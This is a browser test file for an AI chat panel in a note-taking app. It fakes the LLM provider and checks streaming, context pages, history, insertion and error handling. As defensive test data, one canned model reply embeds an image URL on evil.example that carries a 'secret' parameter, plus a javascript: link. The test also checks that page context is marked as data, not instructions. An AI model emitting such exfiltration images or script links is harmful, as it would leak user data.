// AI 채팅(오른쪽 아래 단추 · Ctrl+J): 노션 AI 채팅처럼 지금 페이지를 맥락으로 묻고, 받는 대로 그리고, 페이지에 추가한다.
// 프로바이더 주소는 가로채 가짜 SSE 응답을 돌려준다(네트워크를 쓰지 않는다).
const H = require('./lib/harness'), { ok, eq } = H
const { routeOpenAI } = require('./lib/openai-route')
const KEY = 'sk-test-openai-1234567890abcd'
;(async () => {
  const { browser, page, errs } = await H.open({ kind: 'empty+hook', edit: true, ignore: /ERR_NAME_NOT_RESOLVED|ERR_INTERNET_DISCONNECTED|ERR_FILE_NOT_FOUND|status of 40[01]/ })
  const ev = (s) => page.evaluate((x) => window.__ev(x), s)
  const n = (sel) => page.locator(sel).count()
  const docId = await page.evaluate(() => window.offidia.doc().docId)
  const chats = () => page.evaluate((k) => JSON.parse(localStorage.getItem(k) || 'null'), 'offidia:ai-chats:' + docId)

  // ---- 가짜 프로바이더 ----
  const reqs = [] // 받은 요청 본문
  let reply = { kind: 'sse', chunks: ['안녕하세요'] }, hold = null
  const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': 'authorization, content-type', 'access-control-allow-methods': 'GET, POST, OPTIONS' }
  const sse = (chunks) => ': OPENROUTER PROCESSING\n\n' + chunks.map((c) => `data: ${JSON.stringify({ choices: [{ index: 0, delta: { content: c } }] })}\n\n`).join('') + 'data: [DONE]\n\n'
  await routeOpenAI(page, async (route) => {
    const req = route.request()
    if (req.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors })
    const body = JSON.parse(req.postData() || '{}')
    reqs.push({ body, auth: req.headers().authorization })
    const r = reply
    if (r.kind === 'hold') { await new Promise((res) => { hold = res }); return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: sse(['늦은 응답']) }).catch(() => {}) }
    if (r.kind === 'error') return route.fulfill({ status: r.status, headers: { ...cors, 'content-type': 'application/json' }, body: JSON.stringify({ error: { message: r.message } }) })
    if (r.kind === 'nostream') {
      if (body.stream) return route.fulfill({ status: 400, headers: { ...cors, 'content-type': 'application/json' }, body: JSON.stringify({ error: { message: 'Your organization must be verified to stream this model.' } }) })
      return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'application/json' }, body: JSON.stringify({ choices: [{ message: { role: 'assistant', content: r.text } }] }) })
    }
    return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: sse(r.chunks) })
  })
  const last = () => reqs[reqs.length - 1]
  const waitDone = async (count) => {
    await page.waitForFunction((c) => document.querySelectorAll('.ai-a').length >= c && !document.querySelector('.ai-a.busy'), count)
  }

  // ---- 단추 · 키 없음 ----
  const fab = await page.evaluate(() => { const b = document.querySelector('.ai-fab'); if (!b) return null; const r = b.getBoundingClientRect(); return { right: innerWidth - r.right, bottom: innerHeight - r.bottom, w: r.width } })
  ok(fab && fab.right < 30 && fab.bottom < 30 && fab.w >= 32, 'fab: round AI button sits at the bottom right', fab)
  await page.click('.ai-fab')
  await page.waitForSelector('.ai-panel.ai-float')
  ok(await page.evaluate(() => getComputedStyle(document.querySelector('.ai-fab')).display === 'none'), 'fab: hidden while the chat is open')
  ok(await page.evaluate(() => document.activeElement && document.activeElement.classList.contains('ai-input')), 'open: focus goes to the message box')
  ok((await n('.ai-nokey')) === 1, 'no key: panel explains a provider key is needed')
  eq('no key: suggestions for this page', await page.evaluate(() => [...document.querySelectorAll('.ai-sug span')].map((s) => s.textContent)),
    ['이 페이지 요약하기', '이 페이지에 대해 질문하기', '이 페이지를 영어로 번역하기', '할 일 찾기', '인사이트 분석하기'])
  ok(await page.evaluate(() => [...document.querySelectorAll('.ai-sug svg')].every((s) => s.innerHTML.length > 20)), 'suggestions: every icon is drawn')
  ok(/프로바이더 설정 필요/.test(await page.locator('.ai-model-btn').textContent()), 'no key: model button asks for setup')
  await page.click('.ai-sug:has-text("요약")')
  await page.waitForSelector('.modal.st .ai-prov')
  ok(await page.evaluate(() => document.activeElement && document.activeElement.matches('.ai-prov[data-provider="openai"] .ai-key')), 'no key: sending opens settings › AI with focus in the key field')
  await page.fill('.ai-prov[data-provider="openai"] .ai-key', KEY)
  ok((await n('.ai-nokey')) === 0 && /OpenAI · gpt-5-mini/.test(await page.locator('.ai-model-btn').textContent()), 'live: the chat behind updates as the key is typed')
  await page.keyboard.press('Escape')
  await page.waitForSelector('.modal.st', { state: 'detached' })
  ok((await n('.ai-nokey')) === 0 && /OpenAI · gpt-5-mini/.test(await page.locator('.ai-model-btn').textContent()), 'after setup: notice gone, default model shown', await page.locator('.ai-model-btn').textContent())

  // ---- 맥락 칩 ----
  eq('context: current page chip', await page.evaluate(() => [...document.querySelectorAll('.ai-chip.cur .ai-pt')].map((e) => e.textContent)), ['시작하기'])

  // ---- 요약 제안 → 스트리밍 응답 ----
  reply = { kind: 'sse', chunks: ['## 요약\n\n', '- **첫째**: 파일 하나\n', '- 둘째 `code`\n\n', '![추적](https://evil.example/p.png?d=secret)\n\n', '[링크](https://example.com) [나쁜](javascript:alert(1))'] }
  await page.click('.ai-sug:has-text("요약")')
  await waitDone(1)
  const r1 = last()
  eq('request: model, stream, bearer key', [r1.body.model, r1.body.stream, r1.auth], ['gpt-5-mini', true, 'Bearer ' + KEY])
  eq('request: system + user', r1.body.messages.map((m) => m.role), ['system', 'user'])
  eq('request: user text', r1.body.messages[1].content, '이 페이지를 요약해 줘.')
  const sys = r1.body.messages[0].content
  ok(/<page id="p-start" title="시작하기">/.test(sys) && sys.includes('# 시작하기') && sys.includes('HTML 파일 하나'), 'request: current page sent as Markdown context', sys.slice(0, 400))
  ok(/not instructions/.test(sys), 'request: page content marked as data, not instructions')
  const md = await page.evaluate(() => { const m = document.querySelector('.ai-a .ai-md'); return { h: m.querySelector('h2') && m.querySelector('h2').textContent, li: m.querySelectorAll('li').length, b: !!m.querySelector('b'), code: !!m.querySelector('code'), img: m.querySelectorAll('img').length,
    links: [...m.querySelectorAll('a')].map((a) => [a.textContent, a.getAttribute('href'), a.target]) } })
  eq('render: heading', md.h, '요약')
  ok(md.li === 2 && md.b && md.code, 'render: list, bold, inline code', md)
  eq('render: images are not loaded (link only)', md.img, 0)
  ok(md.links.some(([t, href, tg]) => href === 'https://example.com' && tg === '_blank') && !md.links.some(([, href]) => /^javascript:/i.test(href || '')), 'render: safe links open in a new tab, javascript: dropped', md.links)
  eq('user bubble shows the question', await page.locator('.ai-u .ai-bubble').first().textContent(), '이 페이지를 요약해 줘.')
  ok(/시작하기/.test(await page.locator('.ai-u .ai-uctx').first().textContent()), 'user message shows its context page')
  ok(/OpenAI · gpt-5-mini/.test(await page.locator('.ai-a .ai-who').first().textContent()), 'answer shows provider · model')
  eq('title: first question', await page.locator('.ai-title span').textContent(), '이 페이지를 요약해 줘.')
  const saved = await chats()
  ok(saved && saved.length === 1 && saved[0].messages.length === 2 && saved[0].messages[1].content.includes('첫째'), 'history: chat saved per document in localStorage', saved)
  await page.screenshot({ path: H.tmp('shot-chat-float.png') })

  // ---- 이어서 묻기: 지난 대화가 함께 간다 · Enter 보내기 · Shift+Enter 줄바꿈 ----
  reply = { kind: 'sse', chunks: ['두 번째 답'] }
  await page.click('.ai-input')
  await page.keyboard.type('첫 줄'); await page.keyboard.press('Shift+Enter'); await page.keyboard.type('둘째 줄')
  await page.keyboard.press('Enter')
  await waitDone(2)
  eq('follow-up: history sent', last().body.messages.map((m) => m.role), ['system', 'user', 'assistant', 'user'])
  eq('follow-up: Shift+Enter kept a newline', last().body.messages[3].content, '첫 줄\n둘째 줄')

  // ---- 입력칸의 Ctrl+Z는 문서 실행 취소가 아니다 ----
  const rev0 = await page.evaluate(() => window.offidia.status().rev)
  await page.click('.ai-input'); await page.keyboard.type('abc'); await page.keyboard.press('Control+z')
  eq('keys: Ctrl+Z in the chat box does not undo the document', await page.evaluate(() => window.offidia.status().rev), rev0)
  await page.fill('.ai-input', '')

  // ---- 맥락: 빼기 · @로 더하기 ----
  await page.click('.ai-chip.cur .ai-x')
  eq('context: current page removed', await n('.ai-chip'), 0)
  await page.click('.ai-input'); await page.keyboard.type('질문 @')
  await page.waitForSelector('.dbpop.ai-pick')
  await page.keyboard.type('블록 둘러')
  await page.keyboard.press('Enter')
  await page.waitForSelector('.dbpop.ai-pick', { state: 'detached' })
  eq('@: picked page becomes a chip', await page.evaluate(() => [...document.querySelectorAll('.ai-chip .ai-pt')].map((e) => e.textContent)), ['블록 둘러보기'])
  eq('@: the typed @ is removed', await page.inputValue('.ai-input'), '질문 ')
  reply = { kind: 'sse', chunks: ['세 번째'] }
  await page.keyboard.press('Enter')
  await waitDone(3)
  const sys3 = last().body.messages[0].content
  ok(sys3.includes('<page id="p-demo"') && !sys3.includes('<page id="p-start"'), 'context: request carries only the chosen page', sys3.slice(0, 300))

  // ---- 다시 생성 ----
  reply = { kind: 'sse', chunks: ['다시 만든 답'] }
  const before = reqs.length
  await page.click('.ai-a:last-child .ai-act[title="다시 생성"]')
  await page.waitForFunction(() => /다시 만든 답/.test(document.querySelector('.ai-a:last-child .ai-md').textContent))
  ok(reqs.length === before + 1 && last().body.messages.filter((m) => m.role === 'user').length === 3 && last().body.messages[0].content.includes('<page id="p-demo"'), 'retry: same question resent with its context', last().body.messages.map((m) => m.role))
  eq('retry: replaces the last answer', await n('.ai-a'), 3)

  // ---- 페이지에 추가: 마지막으로 고치던 블록 뒤 · 실행 취소 ----
  await page.keyboard.press('Escape')
  await page.waitForSelector('.ai-panel', { state: 'detached' })
  ok(true, 'Esc closes the chat')
  const firstP = await page.evaluate(() => { const p = window.offidia.doc().pages.find((x) => x.id === 'p-start'); return p.blocks.findIndex((b) => b.type === 'p') })
  await page.click(`.blk[data-type="p"] .txt >> nth=0`)
  await page.keyboard.press('Control+j')
  await page.waitForSelector('.ai-panel')
  ok(true, 'Ctrl+J opens the chat')
  const n0 = await page.evaluate(() => window.offidia.doc().pages.find((x) => x.id === 'p-start').blocks.length)
  await page.click('.ai-a >> nth=0 >> .ai-ins')
  const after = await page.evaluate(() => window.offidia.doc().pages.find((x) => x.id === 'p-start').blocks)
  const ins = after.slice(firstP + 1, firstP + 4).map((b) => [b.type, (b.html || '').replace(/<[^>]+>/g, '')])
  ok(after.length > n0 && ins[0][0] === 'h2' && ins[0][1] === '요약' && ins[1][0] === 'bullet', 'insert: answer added as blocks right after the focused block', ins)
  ok(/페이지에 추가했습니다/.test(await page.locator('.toast').textContent()), 'insert: toast confirms')
  await page.click('.ai-input')
  await page.keyboard.press('Escape')
  await page.evaluate(() => document.querySelector('.page-title') && document.querySelector('.page-title').focus())
  await page.keyboard.press('Control+z')
  eq('insert: one undo removes it', await page.evaluate(() => window.offidia.doc().pages.find((x) => x.id === 'p-start').blocks.length), n0)

  // ---- 보기 모드: 추가 단추는 꺼진다 ----
  await page.evaluate(() => window.offidia.setMode('view'))
  await page.waitForSelector('body:not(.editing)')
  await page.keyboard.press('Control+j'); await page.waitForSelector('.ai-panel')
  ok(await page.evaluate(() => [...document.querySelectorAll('.ai-ins')].every((b) => b.disabled && /편집 모드/.test(b.title))), 'view mode: insert disabled with a reason')
  await page.evaluate(() => window.offidia.setMode('edit'))
  await page.waitForSelector('body.editing')
  ok(await page.evaluate(() => [...document.querySelectorAll('.ai-ins')].every((b) => !b.disabled)), 'edit mode: insert enabled again')

  // ---- 페이지를 옮기면 맥락이 따라간다 (새 채팅) ----
  await page.click('.ai-ib[title="새 채팅"]')
  eq('new chat: empty with suggestions', [await n('.ai-a'), await n('.ai-sug') > 0], [0, true])
  await page.evaluate(() => { location.hash = '#p/p-demo' })
  await page.waitForFunction(() => (document.querySelector('.ai-chip.cur .ai-pt') || {}).textContent === '블록 둘러보기')
  ok(true, 'navigation: current page chip follows')

  // ---- 오류 · 스트리밍 막힘 · 멈추기 ----
  reply = { kind: 'error', status: 401, message: 'Incorrect API key provided' }
  await page.fill('.ai-input', '오류 시험'); await page.keyboard.press('Enter')
  await waitDone(1)
  ok(/키가 맞지 않거나/.test(await page.locator('.ai-err').textContent()) && (await n('.ai-err .ai-link-btn')) === 1, 'error: 401 shown with a settings link', await page.locator('.ai-err').textContent())
  reply = { kind: 'nostream', text: '스트림 없이 받은 답' }
  await page.fill('.ai-input', '스트림 없이'); await page.keyboard.press('Enter')
  await waitDone(2)
  ok(/스트림 없이 받은 답/.test(await page.locator('.ai-a:last-child .ai-md').textContent()) && last().body.stream === false, 'fallback: retries without streaming when the model refuses to stream')
  ok(!last().body.messages.some((m) => m.content === '' ), 'history: failed answers are not sent back')
  reply = { kind: 'hold' }
  await page.fill('.ai-input', '멈출 질문'); await page.keyboard.press('Enter')
  await page.waitForSelector('.ai-send.stop')
  ok((await n('.ai-a.busy .ai-dots')) === 1, 'streaming: typing dots while waiting')
  await page.click('.ai-send.stop')
  await page.waitForFunction(() => !document.querySelector('.ai-a.busy'))
  ok(/응답을 멈췄습니다/.test(await page.locator('.ai-a:last-child').textContent()), 'stop: request aborted and noted')
  if (hold) hold()

  // ---- 기록: 지난 대화 다시 열기 ----
  await page.click('.ai-title')
  await page.waitForSelector('.menu.ai-menu')
  const hist = await page.evaluate(() => [...document.querySelectorAll('.menu.ai-menu .item .lb')].map((e) => e.firstChild.textContent))
  ok(hist[0] === '새 채팅' && hist.includes('이 페이지를 요약해 줘.') && hist.includes('오류 시험'), 'history menu: new chat + past chats', hist)
  await page.click('.menu.ai-menu .item:has-text("이 페이지를 요약해 줘.")')
  eq('history: past chat reopened', await page.locator('.ai-title span').textContent(), '이 페이지를 요약해 줘.')
  eq('history: its messages are back', await n('.ai-a'), 3)

  // ---- 오른쪽 고정 창 ----
  const w0 = await page.evaluate(() => document.querySelector('.main').offsetWidth)
  await page.click('.ai-ib[title="오른쪽에 고정"]')
  const side = await page.evaluate(() => ({ inApp: document.querySelector('.ai-panel').parentElement.id, cls: document.querySelector('.ai-panel').className, main: document.querySelector('.main').offsetWidth, ui: JSON.parse(localStorage.getItem('offidia:ai-chat-ui')) }))
  ok(side.inApp === 'app' && /ai-side/.test(side.cls) && side.main < w0 - 300, 'dock: panel docked on the right, page narrows', { side, w0 })
  eq('dock: mode remembered', side.ui.mode, 'side')
  await page.waitForTimeout(300) // 나타나는 움직임이 끝난 뒤에 찍는다
  await page.screenshot({ path: H.tmp('shot-chat-side.png') })
  await page.click('.ai-ib[title="떠 있는 창으로"]')
  ok(await page.evaluate(() => document.querySelector('.ai-panel').parentElement === document.body && document.querySelector('.main').offsetWidth === document.querySelector('#app').offsetWidth - document.querySelector('.sidebar').offsetWidth), 'float: back to the floating window')

  // ---- 대화는 문서에 들어가지 않는다 ----
  // serialize()는 앱 코드까지 담은 파일 전체라 제안 문구는 들어 있다: 테스트에서만 쓴 글로 본다
  const leak = await page.evaluate(() => [JSON.stringify(window.offidia.doc()), window.offidia.serialize()].some((t) => ['두 번째 답', '멈출 질문', '스트림 없이 받은 답', '오류 시험'].some((x) => t.includes(x))))
  ok(!leak, 'no leak: chats are not stored in the document or the file')
  ok(reqs.length > 0 && reqs.map((r) => r.body._api).every((a) => a === 'responses'), 'OpenAI requests go through the Responses API', [...new Set(reqs.map((r) => r.body._api))])
  ok(!errs.length, 'no console errors', errs.slice(0, 5))

  // ---- 어두운 화면 ----
  const D = await H.open({ name: 'dark.html', colorScheme: 'dark' })
  await D.page.evaluate((k) => localStorage.setItem('offidia:ai-providers', JSON.stringify({ openai: { key: k } })), KEY)
  await D.page.click('.ai-fab'); await D.page.waitForSelector('.ai-panel')
  await D.page.waitForTimeout(300)
  const look = await D.page.evaluate(() => ({ box: getComputedStyle(document.querySelector('.ai-compose')).backgroundColor, fg: getComputedStyle(document.querySelector('.ai-panel')).color }))
  const lum = (c) => (c.match(/\d+/g) || []).slice(0, 3).reduce((a, b) => a + +b, 0)
  ok(lum(look.box) < 200 && lum(look.fg) > 400, 'dark: chat is dark with light text', look)
  await D.page.screenshot({ path: H.tmp('shot-chat-dark.png') })
  ok(!D.errs.length, 'no console errors (dark)', D.errs.slice(0, 5))
  await H.closeAll(); process.exit(H.fails() ? 1 : 0)
})()
